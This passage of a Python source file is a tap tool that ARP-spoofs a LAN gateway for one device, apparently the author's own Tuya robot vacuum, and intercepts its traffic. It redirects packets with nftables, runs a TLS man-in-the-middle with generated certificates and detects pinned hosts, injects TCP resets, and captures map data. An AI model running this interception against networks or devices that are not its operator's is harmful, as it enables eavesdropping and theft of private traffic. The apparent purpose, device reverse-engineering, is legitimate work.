                    return profile
            return None

    def ingest_found(host: str, payloads: list[tuple[str, bytes]]) -> None:
        now = time.time()
        for fname, blob in payloads:
            key = f"{fname}:{len(blob)}:{hash(blob[:256])}"
            if now - recent_digests.get(key, 0) < 1.5:
                continue
            recent_digests[key] = now
            try:
                res = push_captured_binary(args.vacuum_api, fname, blob)
                state.add_capture(fname, len(blob), host, res)
                print(f"[CAPTURE] {fname} ({len(blob)} B) from {host} -> {res.get('kind')}", flush=True)
            except Exception as exc:
                print(f"[CAPTURE-ERR] {fname} from {host}: {exc}", flush=True)

    def inspect_buffer(host_label: str, buf: bytearray, direction: str) -> None:
        msgs = consume_http_messages(buf)
        if not msgs:
            return
        for msg in msgs:
            if direction == "c2s":
                ct = msg["headers"].get("content-type", "-")
                print(
                    f"[HTTP] {host_label} {msg['method']} {msg['target'][:120]} ({len(msg['body'])} B, ct={ct})",
                    flush=True,
                )
        payloads = extract_map_payloads_from_messages(msgs)
        if payloads:
            ingest_found(host_label, payloads)

    def relay_plain(client: socket.socket, upstream: socket.socket, first: bytes, host_label: str, inspect_http: bool) -> None:
        buf_c2s = bytearray(first) if inspect_http else bytearray()
        buf_s2c = bytearray()
        if first:
            upstream.sendall(first)
            if inspect_http:
                inspect_buffer(host_label, buf_c2s, "c2s")
        client.settimeout(1.0)
        upstream.settimeout(1.0)
        while not stop.is_set():
            ready, _, _ = select.select([client, upstream], [], [], 0.5)
            if not ready:
                continue
            for sock in ready:
                try:
                    data = sock.recv(65536)
                except (ssl.SSLError, OSError):
                    data = b""
                if not data:
                    if inspect_http:
                        if buf_c2s:
                            inspect_buffer(host_label, buf_c2s, "c2s")
                        if buf_s2c:
                            inspect_buffer(host_label, buf_s2c, "s2c")
                    return
                if sock is client:
                    upstream.sendall(data)
                    if inspect_http and len(buf_c2s) < 4 * 1024 * 1024:
                        buf_c2s.extend(data)
                        inspect_buffer(host_label, buf_c2s, "c2s")
                else:
                    client.sendall(data)
                    if inspect_http and len(buf_s2c) < 4 * 1024 * 1024:
                        buf_s2c.extend(data)
                        inspect_buffer(host_label, buf_s2c, "s2c")

    class TCPTapHandler(socketserver.BaseRequestHandler):
        def handle(self) -> None:
            sport = self.client_address[1]
            with tracked_lock:
                tracked_sports.add(sport)
            try:
                dst = self.request.getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)
                orig_port = struct.unpack("!H", dst[2:4])[0]
                orig_ip = socket.inet_ntoa(dst[4:8])
            except Exception:
                return
            try:
                self.request.settimeout(4.0)
                peek = self.request.recv(4096, socket.MSG_PEEK)
                if not peek:
                    return
                tls_info = parse_tls_client_hello(peek)
                if tls_info is None:
                    first = self.request.recv(4096)
                    state.add_conn(orig_ip, orig_port, None, "http-inspect")
                    with socket.create_connection((orig_ip, orig_port), timeout=6.0) as up:
                        relay_plain(self.request, up, first, f"{orig_ip}:{orig_port}", inspect_http=True)
                    return

                sni = tls_info.get("sni")
                host_key = (sni or orig_ip).lower()
                if args.passthrough_only or is_host_pinned(sni, state.pinned_hosts) or is_host_pinned(orig_ip, state.pinned_hosts):
                    first = self.request.recv(4096)
                    state.add_conn(orig_ip, orig_port, sni, "tls-passthrough")
                    with socket.create_connection((orig_ip, orig_port), timeout=6.0) as up:
                        relay_plain(self.request, up, first, host_key, inspect_http=False)
                    return

                profile = select_tls_profile(host_key, tls_info)
                if profile is None:
                    state.mark_pinned(host_key)
                    first = self.request.recv(4096)
                    state.add_conn(orig_ip, orig_port, sni, "tls-passthrough")
                    with socket.create_connection((orig_ip, orig_port), timeout=6.0) as up:
                        relay_plain(self.request, up, first, host_key, inspect_http=False)
                    return

                chain_order, key_kind = profile
                ctx = ca.context_for(sni or orig_ip, chain_order=chain_order, key_kind=key_kind)
                try:
                    tls_client = ctx.wrap_socket(self.request, server_side=True)
                except ssl.SSLError as exc:
                    ciphers_hex = ",".join(f"{c:04x}" for c in tls_info.get("ciphers", [])[:12])
                    with tls_profile_lock:
                        host_failed_profiles.setdefault(host_key, set()).add(profile)
                    next_profile = select_tls_profile(host_key, tls_info)
                    if next_profile is None:
                        state.mark_pinned(host_key)
                        state.add_conn(orig_ip, orig_port, sni, "tls-pinned-detected")
                        print(
                            f"[PINNED] {host_key} ({orig_ip}:{orig_port}) profile={chain_order}/{key_kind} "
                            f"ver={tls_info.get('version')} ciphers=[{ciphers_hex}]: {exc} -> passthrough",
                            flush=True,
                        )
                    else:
                        state.add_conn(orig_ip, orig_port, sni, f"tls-retry-{next_profile[0]}-{next_profile[1]}")
                        print(
                            f"[TLS-RETRY] {host_key} ({orig_ip}:{orig_port}) profile={chain_order}/{key_kind} "
                            f"ver={tls_info.get('version')} ciphers=[{ciphers_hex}]: {exc} -> next {next_profile[0]}/{next_profile[1]}",
                            flush=True,
                        )
                    return

                with tls_profile_lock:
                    host_good_profile[host_key] = profile
                state.mark_mitm(host_key)
                state.add_conn(orig_ip, orig_port, sni, f"tls-mitm-{chain_order}-{key_kind}")
                print(
                    f"[MITM-OK] {host_key} ({orig_ip}:{orig_port}) profile={chain_order}/{key_kind} cipher={tls_client.cipher()}",
                    flush=True,
                )
                up_ctx = ssl.create_default_context()
                with socket.create_connection((orig_ip, orig_port), timeout=6.0) as raw_up:
                    with up_ctx.wrap_socket(raw_up, server_hostname=sni or orig_ip) as tls_up:
                        relay_plain(tls_client, tls_up, b"", host_key, inspect_http=True)
                tls_client.close()
            except Exception:
                return
            finally:
                with tracked_lock:
                    tracked_sports.discard(sport)

    class ThreadingTCP(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
        daemon_threads = True

    def udp_forward_loop(listen_port: int, upstream_hosts: list[tuple[str, int]], is_dns: bool) -> None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((local_ip, listen_port))
        sock.settimeout(0.5)
        while not stop.is_set():
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                continue
            except Exception:
                break
            if is_dns:
                qname, qtype = parse_dns_query(data)
                state.add_dns(qname, qtype)
            for target in upstream_hosts:
                try:
                    up = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    up.settimeout(2.5)
                    up.sendto(data, target)
                    resp, _ = up.recvfrom(4096)
                    up.close()
                    sock.sendto(resp, addr)
                    break
                except Exception:
                    continue
        sock.close()

    rules = build_nft_rules(
        table=TABLE_NAME,
        interface=args.interface,
        target_mac=args.silly_mac.lower(),
        target_ip=silly_ip,
        lan_cidr=lan_cidr,
        local_ip=local_ip,
        tcp_port=args.tcp_port,
        dns_port=args.dns_port,
        ntp_port=args.ntp_port,
    )

    link = RawLink(args.interface)
    tcp_srv = ThreadingTCP((local_ip, args.tcp_port), TCPTapHandler)
    threading.Thread(target=tcp_srv.serve_forever, daemon=True).start()
    threading.Thread(
        target=udp_forward_loop,
        args=(args.dns_port, [("1.1.1.1", 53), ("8.8.8.8", 53)], True),
        daemon=True,
    ).start()
    threading.Thread(
        target=udp_forward_loop,
        args=(args.ntp_port, [("time.cloudflare.com", 123), ("pool.ntp.org", 123)], False),
        daemon=True,
    ).start()

    applied = False
    reset_sent: set[tuple[int, str, int]] = set()
    try:
        subprocess.run([nft, "delete", "table", "ip", TABLE_NAME], stderr=subprocess.DEVNULL, check=False)
        subprocess.run([nft, "-f", "-"], input=rules, text=True, check=True)
        applied = True
        state.write(active=True)
        print(
            f"READY: single-device tap active for {args.silly_mac} ({silly_ip}) via {args.interface} ({local_ip}); gateway {args.gateway}.",
            flush=True,
        )
        next_arp = 0.0
        next_status = 0.0
        last_reassert = 0.0
        lan_net = ipaddress.IPv4Network(lan_cidr, strict=False)
        while not stop.is_set():
            now = time.monotonic()
            if now >= next_arp:
                link.send(arp_reply(local_mac, args.gateway, silly_mac, silly_ip))
                next_arp = now + 1.0
            if now >= next_status:
                state.write(active=True)
                next_status = now + 5.0
            frame = link.recv()
            if frame is None:
                if link.down:
                    stop.wait(1.0)
                continue
            if reassert_needed(frame, target_mac=silly_mac, gateway_ip_b=gw_ip_b, gateway_mac=gw_mac):
                if now - last_reassert >= 0.05:
                    link.send(arp_reply(local_mac, args.gateway, silly_mac, silly_ip))
                    last_reassert = now
                continue
            if len(frame) < 34 or frame[:6] != local_mac or frame[6:12] != silly_mac or frame[12:14] != b"\x08\x00":
                continue
            ip_pkt = frame[14:]
            proto = ip_pkt[9]
            ihl = (ip_pkt[0] & 0x0F) * 4
            dst_str = socket.inet_ntoa(ip_pkt[16:20])
            if ipaddress.IPv4Address(dst_str) in lan_net:
                continue
            if proto == 1:
                rep = make_icmp_echo_reply(local_mac, silly_mac, ip_pkt)
                if rep:
                    link.send(rep)
            elif proto == 6 and len(ip_pkt) >= ihl + 20:
                sport, dport, _seq, ack = struct.unpack("!HHII", ip_pkt[ihl : ihl + 12])
                flags = ip_pkt[ihl + 13]
                if flags & 0x02:
                    with tracked_lock:
                        tracked_sports.add(sport)
                else:
                    with tracked_lock:
                        is_tracked = sport in tracked_sports
                    if not is_tracked and (sport, dst_str, dport) not in reset_sent:
                        reset_sent.add((sport, dst_str, dport))
                        if len(reset_sent) > 256:
                            reset_sent.clear()
                        link.send(
                            make_tcp_rst(local_mac, silly_mac, ip_pkt[16:20], ip_pkt[12:16], dport, sport, ack)
                        )
    finally:
        stop.set()
        if applied:
            subprocess.run([nft, "delete", "table", "ip", TABLE_NAME], stderr=subprocess.DEVNULL, check=False)
        for _ in range(5):
            link.send(arp_reply(gw_mac, args.gateway, silly_mac, silly_ip, eth_src=local_mac))
            time.sleep(0.1)
        tcp_srv.shutdown()
        tcp_srv.server_close()
        link.close()
        ca.cleanup()
        state.write(active=False)
        print("STOPPED: nft table deleted and Silly gateway ARP restored.", flush=True)


def main() -> None:
    default_status = str(Path(__file__).resolve().parent.parent / "data" / "tap_status.json")
    parser = argparse.ArgumentParser(description="Safe single-device map/traffic tap for Tuya robot vacuum")
    parser.add_argument("--interface", required=True)
    parser.add_argument("--device-mac", "--silly-mac", dest="silly_mac", required=True)
    parser.add_argument("--device-ip", "--silly-ip", dest="silly_ip", required=True)
    parser.add_argument("--gateway", required=True)
    parser.add_argument("--tcp-port", type=int, default=19443)
    parser.add_argument("--dns-port", type=int, default=19053)
    parser.add_argument("--ntp-port", type=int, default=19123)
    parser.add_argument("--vacuum-api", default="http://127.0.0.1:53420")
    parser.add_argument("--status-file", default=default_status)
    parser.add_argument("--passthrough-only", action="store_true")
    run_tap(parser.parse_args())


if __name__ == "__main__":
    main()
